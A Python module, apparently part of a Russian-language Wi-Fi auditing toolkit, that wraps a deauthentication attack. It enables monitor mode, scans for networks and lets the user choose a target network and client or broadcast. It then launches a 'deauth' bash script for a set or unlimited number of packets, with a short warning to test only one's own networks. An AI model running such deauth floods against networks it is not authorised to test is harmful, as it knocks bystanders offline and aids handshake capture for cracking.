"""Модуль проверки устойчивости Wi-Fi подключений с автосканом и выбором сети по номеру."""

from __future__ import annotations

from v1wifi.core import (
    WifiNetwork,
    choose_target_network,
    ensure_monitor_interface,
    is_valid_channel,
    load_config,
    parse_int_in_range,
    prompt_with_default,
    run_bash,
)
from v1wifi.oui import lookup_vendor
from v1wifi.ui import YELLOW, print_gradient_banner, style

BANNER = r'''
██╗░░░██╗░░███╗░░░██╗░░░░░░░██╗██╗███████╗██╗░░░░░░██████╗░███████╗░█████╗░██╗░░░██╗████████╗██╗░░██╗
██║░░░██║░████║░░░██║░░██╗░░██║██║██╔════╝██║░░░░░░██╔══██╗██╔════╝██╔══██╗██║░░░██║╚══██╔══╝██║░░██║
╚██╗░██╔╝██╔██║░░░╚██╗████╗██╔╝██║█████╗░░██║█████╗██║░░██║█████╗░░███████║██║░░░██║░░░██║░░░███████║
░╚████╔╝░╚═╝██║░░░░████╔═████║░██║██╔══╝░░██║╚════╝██║░░██║██╔══╝░░██╔══██║██║░░░██║░░░██║░░░██╔══██║
░░╚██╔╝░░███████╗░░╚██╔╝░╚██╔╝░██║██║░░░░░██║░░░░░░██████╔╝███████╗██║░░██║╚██████╔╝░░░██║░░░██║░░██║
░░░╚═╝░░░╚══════╝░░░╚═╝░░░╚═╝░░╚═╝╚═╝░░░░░╚═╝░░░░░░╚═════╝░╚══════╝╚═╝░░╚═╝░╚═════╝░░░░╚═╝░░░╚═╝░░╚═╝
'''


def _choose_client_mac(network: WifiNetwork, default_client: str = "") -> str:
    """Позволяет выбрать подключённого клиента по номеру или отправить broadcast deauth."""
    if not network.clients:
        return default_client

    print(f"\nКлиенты, обнаруженные в сети {network.essid} ({network.bssid}):")
    print("  [0] Все клиенты (broadcast)")
    for idx, client in enumerate(network.clients, start=1):
        vendor = lookup_vendor(client.mac, max_len=18)
        print(f"  [{idx}] {client.mac} ({vendor}, PWR={client.power}, PKTS={client.packets})")

    while True:
        raw = prompt_with_default("Выберите номер клиента", "0")
        if raw == "0":
            return ""
        idx = parse_int_in_range(raw, 1, len(network.clients))
        if idx is not None:
            return network.clients[idx - 1].mac
        print(f"[!] Укажите число от 0 до {len(network.clients)}.")


def main() -> None:
    """Автоматически включает monitor, сканирует сети и даёт выбрать цель по номеру."""
    print_gradient_banner(BANNER, "Проверка устойчивости клиентских подключений (Deauth)")
    print(style("[!] Используйте данный режим только для тестирования собственных сетей.\n", YELLOW))
    config = load_config()

    iface = ensure_monitor_interface(config)
    if not iface:
        return

    network = choose_target_network(iface, allow_all=False, allow_manual=True)
    if network is None:
        return

    channel = network.channel
    while not is_valid_channel(channel):
        channel = prompt_with_default(
            "Канал не определился автоматически, введите канал (1-14 или 32-177)",
            str(config.get("default_channel", "1")),
        )

    client_mac = _choose_client_mac(network, str(config.get("default_client_mac", "")))

    default_count = str(config.get("deauth_packet_count", 0))
    while True:
        raw_count = prompt_with_default(
            "Количество пакетов деаутентификации (0 — непрерывно до Ctrl+C)",
            default_count,
        )
        parsed_count = parse_int_in_range(raw_count, 0, 100000)
        if parsed_count is not None:
            break
        print("[!] Введите целое число от 0 до 100000.")

    print(f"\n[+] Цель: {network.essid} ({network.bssid}), канал {channel}, интерфейс {iface}")
    args = [network.bssid, iface, channel, str(parsed_count)]
    if client_mac:
        args.append(client_mac)

    run_bash("deauth", *args)


if __name__ == "__main__":
    main()
